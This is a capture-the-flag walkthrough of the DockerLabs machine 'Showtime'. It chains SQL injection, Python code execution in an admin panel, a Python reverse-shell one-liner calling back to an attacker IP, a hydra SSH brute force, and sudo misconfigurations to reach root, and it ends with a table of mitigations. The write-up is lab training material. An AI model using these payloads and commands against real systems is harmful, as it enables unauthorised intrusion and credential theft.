# 🎰 Showtime — CTF | DockerLabs

> _"Place your bets... the house always wins."_

Writeup for the vulnerable machine **Showtime** from [DockerLabs](https://dockerlabs.es/). Full walkthrough from initial reconnaissance to **root**.

|  |  |
|---|---|
| **Platform** | DockerLabs |
| **Difficulty** | Medium |
| **Techniques** | SQL injection (sqlmap) · Python RCE · Reverse shell · SSH brute force · `sudo`/posh pivot · Writable root script privesc |
| **Target IP** | `172.17.0.2` |
| **Attacker IP** | `172.17.0.1` |

* * *

## 📑 Table of Contents

1. [Reconnaissance](#-1-reconnaissance)
2. [Web enumeration](#-2-web-enumeration)
3. [SQL injection](#-3-sql-injection)
4. [Exploitation — Python RCE](#-4-exploitation--python-rce)
5. [Interactive shell (www-data)](#-5-interactive-shell-www-data)
6. [Loot — the GTA cheat wordlist](#-6-loot--the-gta-cheat-wordlist)
7. [www-data → joe (SSH brute force)](#-7-www-data--joe-ssh-brute-force)
8. [joe → luciano (sudo posh)](#-8-joe--luciano-sudo-posh)
9. [luciano → root (writable sudo script)](#-9-luciano--root-writable-sudo-script)
10. [Attack chain summary](#-attack-chain-summary)
11. [Mitigations](#-mitigations)
12. [References](#-references)

* * *

## 🔍 1. Reconnaissance

We start with a service scan of the target.

```bash
nmap -sV -sC 172.17.0.2
```

![nmap scan](assets/01-nmap.png)

Two ports are open:

- **22/tcp** — OpenSSH 9.6p1 (Ubuntu)
- **80/tcp** — Apache 2.4.58, page title `cs`

With no SSH credentials yet, the web server is our way in.

* * *

## 🌐 2. Web enumeration

The site is a casino-themed landing page with a single **PLAY NOW** button.

![casino website](assets/02-website.png)

There's nothing to attack on the front page, but browsing around turns up a login panel at `/login_page/`.

```
http://172.17.0.2/login_page/auth.php
```

![login page](assets/03-login.png)

A Spanish login form (`Usuario` / `Contraseña`). Any credentials return **"ERROR DE CREDENCIALES"**. The form posts to `auth.php`, so this is the first thing we test for SQL injection.

* * *

## 💉 3. SQL injection

We send the login through Burp and save the raw request to `req.txt`. The body is `usuario=hello&contraseña=world`.

![burp request capture](assets/04-burp-request.png)

Then we feed the saved request straight into sqlmap:

```bash
sqlmap -r req.txt --batch --dump
```

![sqlmap running](assets/05-sqlmap.png)

The `usuario` parameter is injectable. sqlmap identifies MySQL and dumps the `users` database:

![sqlmap dump](assets/06-sqlmap-dump.png)

Table `usuarios`:

```
lucas    : 123321123321
santiago : 123456123456
joe      : MiClaveEsInhackeable
```

> ⚠ **Important detail:** `MiClaveEsInhackeable` means *"MyPasswordIsUnhackable"* — a bit of theme humor. These are the panel credentials, **not** SSH passwords (the SSH user `joe` has a different password we recover later).

* * *

## 💥 4. Exploitation — Python RCE

We log into the panel with the dumped credentials and land on an **Administration Panel**.

```
http://172.17.0.2/login_page/admin-panel.php
```

![admin panel](assets/07-admin-panel.png)

The box literally says *"Type a Python command"* — whatever we submit is executed server-side as Python. We confirm code execution and shell out through `os.system`:

```python
import os; print(os.system('whoami'))
```

![RCE whoami → www-data](assets/08-rce-whoami.png)

The output is `www-data`. We have remote code execution as the web user.

* * *

## 🐚 5. Interactive shell (www-data)

A web form is clumsy, so we upgrade to a proper reverse shell. The bash `/dev/tcp` one-liner and the env-var Python one-liner didn't fire, but the plain Python socket payload worked:

```python
import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("172.17.0.1",4242));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")
```

![reverse shell payloads](assets/09-revshell-payloads.png)

We wrap it in `os.system(...)` / run it through the panel while a listener waits:

```bash
nc -lvnp 4242
```

![www-data shell caught](assets/10-www-data-shell.png)

The listener catches the connection. We're in as **`www-data`** inside the container.

* * *

## 🎮 6. Loot — the GTA cheat wordlist

Enumerating `/tmp`, a root-owned hidden file stands out:

```bash
ls -la /tmp
head /tmp/.hidden_text.txt
```

![GTA cheats in /tmp](assets/11-gta-cheats.png)

The file reads *"Martin, esta es mi lista de mis trucos favoritos de gta sa:"* (*"Martin, here's my list of favourite GTA SA cheats"*), followed by **GTA San Andreas cheat codes** — `HESOYAM`, `UZUMYMW`, `JUMPJET`, `LXGIWYL` … This is a password list in disguise.

Next we check which users exist:

```bash
ls -la /home/
```

![home users](assets/12-home-users.png)

Three users: **`joe`**, **`luciano`**, `ubuntu`.

> ⚠ **Important detail:** The cheats are uppercase, so we lowercase the whole list into a usable wordlist:
> ```bash
> tr "A-Z" "a-z" < pass.txt > pass_lower.txt
> ```

![lowercase wordlist](assets/13-wordlist.png)

* * *

## 🔑 7. www-data → joe (SSH brute force)

With the cheat-code wordlist and the known user `joe`, we brute force SSH:

```bash
hydra -l joe -P pass_lower.txt ssh://172.17.0.2
```

![hydra finds joe's password](assets/14-hydra-joe.png)

Password found: **`chittychittybangbang`**. We `ssh joe@172.17.0.2`.

* * *

## 🪜 8. joe → luciano (sudo posh)

As joe, we check sudo rights:

```bash
sudo -l
```

joe may run `/bin/posh` as **luciano** with no password:

```
User joe may run the following commands on 7fe4c018056d:
    (luciano) NOPASSWD: /bin/posh
```

So we just run it and drop into a shell as luciano:

```bash
sudo --user=luciano /bin/posh
whoami   # luciano
```

![joe → luciano via posh](assets/15-joe-posh-luciano.png)

> ⚠ **Important detail:** `posh` (Policy-compliant Ordinary SHell) is a real shell — running it as another user via `sudo` simply gives us that user's session. No escape trick needed; the misconfiguration *is* the `sudo` rule.

* * *

## 👑 9. luciano → root (writable sudo script)

As luciano, we check sudo again:

```bash
sudo -l
more /home/luciano/script.sh
```

![luciano sudo + script](assets/16-luciano-sudo-script.png)

luciano may run a script as **root** with no password:

```
User luciano may run the following commands on 7fe4c018056d:
    (root) NOPASSWD: /bin/bash /home/luciano/script.sh
```

The script is a reverse shell aimed at `192.168.1.100:4444` — **and the file is owned by luciano**, so we can rewrite it. We point it back at our Docker host (`172.17.0.1`):

```bash
sed -i 's/192.168.1.100/172.17.0.1/' /home/luciano/script.sh
```

![editing the script IP](assets/17-sed-edit.png)

> ⚠ **Important detail:** This is the classic *writable script run as root via sudo* flaw. The `sudo` rule pins a fixed path, but luciano owns that path — so we control exactly what root executes. We only change the callback IP and keep port 4444.

Then start a listener and run the script through sudo:

```bash
# listener
nc -lvnp 4444
# as luciano
sudo /bin/bash /home/luciano/script.sh
```

![root shell](assets/18-root.png)

The script runs as root and connects back:

```
# id
uid=0(root) gid=0(root) groups=0(root)
```

🎉 **We are root!** Machine compromised.

* * *

## 🧩 Attack chain summary

```
SQLi on auth.php  ──►  panel creds  ──►  admin-panel.php Python RCE (www-data)
                                                     │
                                                     ▼
                         Python reverse shell  ──►  www-data shell
                                                     │
                                                     ▼
            /tmp GTA cheats → wordlist + hydra  ──►  joe (SSH)
                                                     │
                                                     ▼
                  sudo -u luciano /bin/posh  ──►  luciano
                                                     │
                                                     ▼
       writable root sudo script (edit IP)  ──►  🏁 ROOT
```

* * *

## 🛡 Mitigations

| Flaw | Recommendation |
|---|---|
| SQL injection in `auth.php` | Use parameterised queries / prepared statements; never build SQL from user input |
| Plaintext passwords in the DB | Store salted password hashes, not cleartext |
| Panel runs user-supplied Python (`exec`/`os.system`) | Never evaluate user input as code; remove the "run command" panel entirely |
| Secret cheat list left in `/tmp` | Don't leave credential material on disk; `/tmp` is world-readable |
| Weak, guessable SSH password | Enforce strong passwords and rate-limit / key-only SSH |
| `sudo` to an interactive shell (`posh`) as another user | Don't grant `sudo` to shells; it's a direct lateral-movement path |
| `sudo` on a user-writable script | The target of a `sudo` rule must be root-owned and non-writable by the invoker |

* * *

## 📚 References

- [GTFOBins — sudo](https://gtfobins.github.io/gtfobins/sudo/)
- [PayloadsAllTheThings — SQL injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)
- [sqlmap](https://sqlmap.org/)
- [DockerLabs](https://dockerlabs.es/)
